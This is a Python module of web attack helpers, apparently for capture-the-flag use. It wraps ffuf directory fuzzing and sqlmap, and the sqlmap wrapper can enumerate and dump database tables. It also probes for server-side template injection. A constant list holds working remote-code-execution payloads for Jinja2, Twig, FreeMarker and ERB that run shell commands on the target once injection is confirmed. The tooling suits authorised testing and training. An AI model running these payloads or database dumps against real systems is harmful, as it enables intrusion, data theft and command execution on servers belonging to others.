"""Active web helpers: directory fuzzing, sqlmap, and SSTI probing.

These tools run only against the URL the user supplies. They are intentionally
conservative (bounded threads, batch mode, low sqlmap risk) and return compact
evidence rather than raw scanner noise.
"""

from __future__ import annotations

import json
import logging
import os
import re
import shutil
import subprocess
import tempfile
import time
from pathlib import Path
from typing import Any
from urllib.parse import parse_qsl, urlencode, urlparse

import requests
import urllib3

LOG = logging.getLogger(__name__)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

DEFAULT_WORDLIST = "/usr/share/wordlists/dirb/common.txt"

SSTI_ARITHMETIC = [
    ("jinja2/twig", "{{1337*1337}}", "1787569"),
    ("freemarker", "${1337*1337}", "1787569"),
    ("erb/ejs", "<%= 1337*1337 %>", "1787569"),
    ("ruby", "#{1337*1337}", "1787569"),
    ("spring", "*{1337*1337}", "1787569"),
    ("generic", "{1337*1337}", "1787569"),
    ("dollar", "${{1337*1337}}", "1787569"),
]

SSTI_EXPLOIT = [
    ("jinja2", "{{ cycler.__init__.__globals__.os.popen('id').read() }}", "uid="),
    ("twig", '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}', "uid="),
    ("freemarker", '${"freemarker.template.utility.Execute"?new()("id")}', "uid="),
    ("erb", "<%= system('id') %>", "uid="),
]


def _run(command: list[str], timeout: float) -> dict[str, Any]:
    started = time.time()
    try:
        proc = subprocess.run(
            command,
            capture_output=True,
            text=True,
            timeout=max(1.0, min(float(timeout), 900.0)),
            check=False,
            env={**os.environ, "NO_COLOR": "1"},
        )
        return {
            "returncode": proc.returncode,
            "stdout": proc.stdout or "",
            "stderr": proc.stderr or "",
            "elapsed": round(time.time() - started, 2),
            "timed_out": False,
        }
    except subprocess.TimeoutExpired as exc:
        return {
            "returncode": -1,
            "stdout": (exc.stdout or "") if isinstance(exc.stdout, str) else "",
            "stderr": (exc.stderr or "") if isinstance(exc.stderr, str) else "",
            "elapsed": round(time.time() - started, 2),
            "timed_out": True,
        }


def _ffuf(url: str, opts: dict[str, Any]) -> dict[str, Any]:
    ffuf = shutil.which("ffuf")
    if not ffuf:
        raise ValueError("ffuf is not installed; use http_parallel with a wordlist instead")
    wordlist = opts.get("wordlist") or DEFAULT_WORDLIST
    if not Path(wordlist).is_file():
        raise ValueError(f"wordlist not found: {wordlist}")
    workdir = Path(tempfile.mkdtemp(prefix="ctf-ffuf-"))
    output = workdir / "results.json"
    command = [
        ffuf,
        "-u", url,
        "-w", wordlist,
        "-of", "json",
        "-o", str(output),
        "-t", str(max(1, min(int(opts.get("threads", 40)), 200))),
        "-timeout", str(max(1, min(int(opts.get("request_timeout", 10)), 60))),
        "-s",
    ]
    if opts.get("extensions"):
        command.extend(["-e", str(opts["extensions"])])
    if str(opts.get("method", "GET")).upper() != "GET":
        command.extend(["-X", str(opts["method"]).upper()])
    if opts.get("data"):
        command.extend(["-d", str(opts["data"])])
    for name, value in (opts.get("headers") or {}).items():
        command.extend(["-H", f"{name}: {value}"])
    if opts.get("cookies"):
        command.extend(["-b", str(opts["cookies"])])
    if opts.get("match_status"):
        command.extend(["-mc", str(opts["match_status"])])
    if opts.get("filter_status"):
        command.extend(["-fc", str(opts["filter_status"])])
    if opts.get("filter_size"):
        command.extend(["-fs", str(opts["filter_size"])])
    if opts.get("filter_words"):
        command.extend(["-fw", str(opts["filter_words"])])
    if opts.get("follow_redirects"):
        command.append("-r")
    run = _run(command, float(opts.get("timeout", 180)))
    results: list[dict[str, Any]] = []
    if output.is_file():
        try:
            payload = json.loads(output.read_text(encoding="utf-8", errors="replace"))
            for item in payload.get("results", []):
                results.append({
                    "input": item.get("input", {}),
                    "status": item.get("status"),
                    "length": item.get("length"),
                    "words": item.get("words"),
                    "lines": item.get("lines"),
                    "url": item.get("url"),
                    "redirect": item.get("redirectlocation", ""),
                    "content_type": item.get("content-type", ""),
                    "duration": item.get("duration"),
                })
        except json.JSONDecodeError:
            pass
    results.sort(key=lambda item: (item.get("status") or 0, item.get("length") or 0))
    return {
        "ok": True,
        "tool": "ffuf",
        "wordlist": wordlist,
        "count": len(results),
        "results": results[:300],
        "elapsed": run["elapsed"],
        "timed_out": run["timed_out"],
        "stderr_tail": run["stderr"][-1000:],
    }


def _sqlmap(url: str, opts: dict[str, Any]) -> dict[str, Any]:
    sqlmap = shutil.which("sqlmap")
    if not sqlmap:
        raise ValueError("sqlmap is not installed")
    workdir = Path(tempfile.mkdtemp(prefix="ctf-sqlmap-"))
    command = [
        sqlmap,
        "-u", url,
        "--batch",
        "--random-agent",
        "--level", str(max(1, min(int(opts.get("level", 2)), 5))),
        "--risk", str(max(1, min(int(opts.get("risk", 1)), 3))),
        "--threads", str(max(1, min(int(opts.get("threads", 4)), 10))),
        "--timeout", str(max(1, min(int(opts.get("request_timeout", 10)), 60))),
        "--retries", "1",
        "--output-dir", str(workdir),
        "--flush-session",
    ]
    if opts.get("data"):
        command.extend(["--data", str(opts["data"])])
    if opts.get("cookie"):
        command.extend(["--cookie", str(opts["cookie"])])
    if opts.get("dbms"):
        command.extend(["--dbms", str(opts["dbms"])])
    if opts.get("technique"):
        command.extend(["--technique", str(opts["technique"])])
    if opts.get("tamper"):
        command.extend(["--tamper", str(opts["tamper"])])
    if opts.get("crawl_depth"):
        command.extend(["--crawl", str(max(1, min(int(opts["crawl_depth"]), 3)))])
    action = str(opts.get("action", "detect")).lower()
    if action in {"dbs", "databases"}:
        command.append("--dbs")
    elif action == "tables":
        command.append("--tables")
        if opts.get("db"):
            command.extend(["-D", str(opts["db"])])
    elif action == "dump":
        command.append("--dump")
        if opts.get("db"):
            command.extend(["-D", str(opts["db"])])
        if opts.get("table"):
            command.extend(["-T", str(opts["table"])])
        if opts.get("columns"):
            command.extend(["-C", str(opts["columns"])])
    run = _run(command, float(opts.get("timeout", 300)))
    output = run["stdout"] + "\n" + run["stderr"]
    injection = [
        line.strip() for line in output.splitlines()
        if re.search(r"(Parameter:|Type:|Title:|Payload:|injection point|is vulnerable)", line, re.I)
    ]
    data_lines = [
        line.strip() for line in output.splitlines()
        if line.strip().startswith(("Database:", "Table:", "[*]", "+", "|"))
    ]
    vulnerable = bool(re.search(r"is vulnerable|injection point", output, re.I)) or bool(injection)
    return {
        "ok": True,
        "tool": "sqlmap",
        "action": action,
        "vulnerable": vulnerable,
        "injection_evidence": list(dict.fromkeys(injection))[:60],
        "data_lines": list(dict.fromkeys(data_lines))[:200],
        "elapsed": run["elapsed"],
        "timed_out": run["timed_out"],
        "output_dir": str(workdir),
        "stdout_tail": run["stdout"][-3000:],
        "stderr_tail": run["stderr"][-1000:],
    }


def _request(
    session: requests.Session,
    url: str,
    method: str,
    param: str,
    value: str,
    data: Any,
    timeout: float,
) -> requests.Response:
    method = (method or "GET").upper()
    headers = {}
    if method == "GET":
        parsed = urlparse(url)
        query = dict(parse_qsl(parsed.query, keep_blank_values=True))
        query[param] = value
        target = parsed._replace(query=urlencode(query)).geturl()
        return session.get(target, timeout=timeout, verify=False, headers=headers)
    if isinstance(data, dict):
        payload = {**data, param: value}
    elif isinstance(data, str) and data:
        payload = dict(parse_qsl(data, keep_blank_values=True))
        payload[param] = value
    else:
        payload = {param: value}
    return session.post(url, data=payload, timeout=timeout, verify=False, headers=headers)


def ssti_probe(
    url: str,
    param: str,
    method: str = "GET",
    data: Any = None,
    headers: dict[str, str] | None = None,
    cookies: dict[str, str] | None = None,
    timeout: float = 15.0,
    exploit: bool = False,
) -> dict[str, Any]:
    session = requests.Session()
    if headers:
        session.headers.update(headers)
    if cookies:
        session.cookies.update(cookies)
    baseline = _request(session, url, method, param, "ctf_baseline_123", data, timeout)
    baseline_text = baseline.text or ""
    probes = []
    for engine, payload, marker in SSTI_ARITHMETIC:
        try:
            response = _request(session, url, method, param, payload, data, timeout)
        except requests.RequestException as exc:
            probes.append({"engine": engine, "payload": payload, "error": str(exc)})
            continue
        hit = marker in (response.text or "") and marker not in baseline_text
        probes.append({
            "engine": engine,
            "payload": payload,
            "marker": marker,
            "hit": hit,
            "status": response.status_code,
            "bytes": len(response.content or b""),
        })
    exploited = []
    if exploit and any(item.get("hit") for item in probes):
        for engine, payload, marker in SSTI_EXPLOIT:
            try:
                response = _request(session, url, method, param, payload, data, timeout)
            except requests.RequestException as exc:
                exploited.append({"engine": engine, "error": str(exc)})
                continue
            body = response.text or ""
            exploited.append({
                "engine": engine,
                "payload": payload,
                "hit": marker in body,
                "status": response.status_code,
                "snippet": body[:1200] if marker in body else "",
            })
    return {
        "ok": True,
        "url": url,
        "param": param,
        "baseline_status": baseline.status_code,
        "probes": probes,
        "hit": any(item.get("hit") for item in probes),
        "exploited": exploited,
        "hint": "" if any(item.get("hit") for item in probes) else "Try JSON bodies, headers, path segments, or a different parameter name.",
    }
